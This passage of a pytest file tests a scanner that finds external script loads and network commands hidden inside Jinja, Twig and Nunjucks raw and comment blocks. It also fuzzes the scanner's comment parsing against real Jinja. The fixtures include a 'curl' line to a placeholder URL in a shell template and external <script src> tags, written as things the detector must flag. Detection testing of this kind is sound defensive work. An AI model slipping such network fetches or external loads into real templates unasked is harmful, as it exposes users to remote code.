    ("{% raw %}@m0z@{% endraw %}{#+ @m1z@ +#}", [False, True]),
    ("{%+ if x %}{# @m0z@ #}{% endif +%}@m1z@", [True, False]),
    ("{{ x }}{%+ raw %}{#\n@m0z@\n#}{% endraw +%}", [False]),
    ("{% raw %}{% endraw %}{# @m0z@ #}{%+ raw %}{# @m1z@ #}{% endraw %}", [True, False]),
]


@pytest.mark.parametrize("src, removed", JINJA_ROWS)
def test_raw_blocks_with_modifiers_are_read_as_jinja_reads_them(src, removed):
    spans = nea._jinja_comment_spans(src)
    assert [any(a <= mk.start() < b for a, b in spans) for mk in re.finditer(r"@m\d+z@", src)] == removed


@pytest.mark.parametrize("rel, text, line", [
    ("t/p.html.j2", "{%+ raw %}{# " + S + " #}{% endraw %}\n", 1),
    ("t/p.html.j2", "{% raw %}{# " + S + " #}{% endraw +%}\n", 1),
    ("templates/p.html", "{% extends 'b.html' %}\n{%+ raw %}{# " + S + " #}{% endraw %}\n", 2),
    ("templates/p.html.twig", "{% verbatim %}{# " + S + " #}{% endverbatim %}\n", 1),
    ("templates/p.twig", "{% verbatim %}\n{#\n" + S + "\n#}\n{% endverbatim %}\n", 3),
    ("templates/p.njk", "{% verbatim %}{# " + S + " #}{% endverbatim %}\n", 1),
    ("templates/p.twig", "{%~ raw ~%}{# " + S + " #}{%~ endraw ~%}\n", 1),
], ids=["plus-raw", "endraw-plus", "page-plus-raw", "twig-verbatim", "twig-verbatim-lines", "nunjucks-verbatim",
        "twig-tilde"])
def test_a_load_inside_a_raw_block_of_any_spelling_is_read(tmp_path, rel, text, line):
    assert (line, "html-external") in _found(tmp_path, rel, text)


def test_a_line_inside_a_plus_raw_block_of_a_script_template_is_read(tmp_path):
    assert _found(tmp_path, "t/a.sh.j2", "{%+ raw %}{#\ncurl " + U + "\n#}{% endraw %}\n") == [
        (2, "script-network-command")]


@pytest.mark.parametrize("rel, text", [
    ("t/p.html.j2", "{%+ raw %}x{% endraw +%}{# " + S + " #}\n"),
    ("templates/p.twig", "{% verbatim %}x{% endverbatim %}{# " + S + " #}\n"),
    ("templates/p.twig", "{%~ raw ~%}x{%~ endraw ~%}{# " + S + " #}\n"),
    # a Jinja raw block opened without `~` is not ended by Twig's `~` spelling (Jinja reads it as text)
    ("t/p.html.j2", "{% raw %}x{%~ endraw %}{% endraw %}{# " + S + " #}\n"),
], ids=["after-plus-raw", "after-verbatim", "after-tilde-raw", "tilde-is-not-a-jinja-end"])
def test_a_comment_after_a_raw_block_of_any_spelling_still_holds_nothing(tmp_path, rel, text):
    assert _found(tmp_path, rel, text) == []


def test_the_jinja_comment_reading_agrees_with_jinja_on_raw_spellings():
    jinja2 = pytest.importorskip("jinja2")
    env = jinja2.Environment()
    pieces = ["{#", "#}", "{#-", "-#}", "+#}", "{#+", "{%+ raw %}", "{%+raw%}", "{%- raw %}", "{% raw -%}",
              "{% raw %}", "{% endraw %}", "{%+ endraw %}", "{% endraw +%}", "{%- endraw -%}", "{{ x }}", "\n", " ",
              "{{ 'a' ~ '}}' ~ 'b' }}", "{%+ if x %}", "{% endif +%}", "{", "}", "#", "%"]
    checked = 0
    for seed in (7, 8):
        rng = random.Random(seed)
        for _ in range(3000):
            parts, k = [], 0
            for _ in range(rng.randint(1, 12)):
                if rng.random() < 0.4:
                    parts.append(f"@m{k}z@")
                    k += 1
                else:
                    parts.append(rng.choice(pieces))
            src = "".join(parts)
            try:
                out = env.from_string(src).render(x="")
            except Exception:
                continue            # a template Jinja refuses renders nothing
            spans = nea._jinja_comment_spans(src)
            for mk in re.finditer(r"@m\d+z@", src):
                if "{% if" in src or "{%+ if" in src:
                    # an `if` that is false drops its text: read as text here, the safe direction
                    if mk.group(0) not in out:
                        continue
                checked += 1
                assert any(a <= mk.start() < b for a, b in spans) == (mk.group(0) not in out), src
    assert checked > 1000


# ---------------------------------------------------------------------------
# A page holding a statement written with `+` or `~` is a template: a one-line `{# ... #}` is a comment there
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("mark", ["+", "~", "-", ""], ids=["plus", "tilde", "minus", "plain"])
def test_a_page_with_a_statement_of_any_spelling_takes_a_one_line_comment(tmp_path, mark):
    # every statement of the page written with the same mark, so the page is a template only if that spelling is read
    text = f'{{%{mark} if x %}}\n{{# <script src="{U}"></script> #}}\n{{%{mark} endif %}}\n'
    assert _found(tmp_path, "p.html", text) == []


@pytest.mark.parametrize("mark", ["+", "~"], ids=["plus", "tilde"])
def test_a_comment_spanning_lines_in_a_page_with_such_a_statement_is_text(tmp_path, mark):
    text = f'{{%{mark} if x %}}\n{{# a\n<script src="{U}"></script> #}}\n{{%{mark} endif %}}\n'
    assert _found(tmp_path, "p.html", text) == [(3, "html-external")]


def test_a_static_page_with_no_statement_reads_a_comment_holding_a_script_as_text(tmp_path):
    assert _found(tmp_path, "p.html", f'<p>x</p>\n{{# <script src="{U}"></script> #}}\n') == [(2, "html-external")]
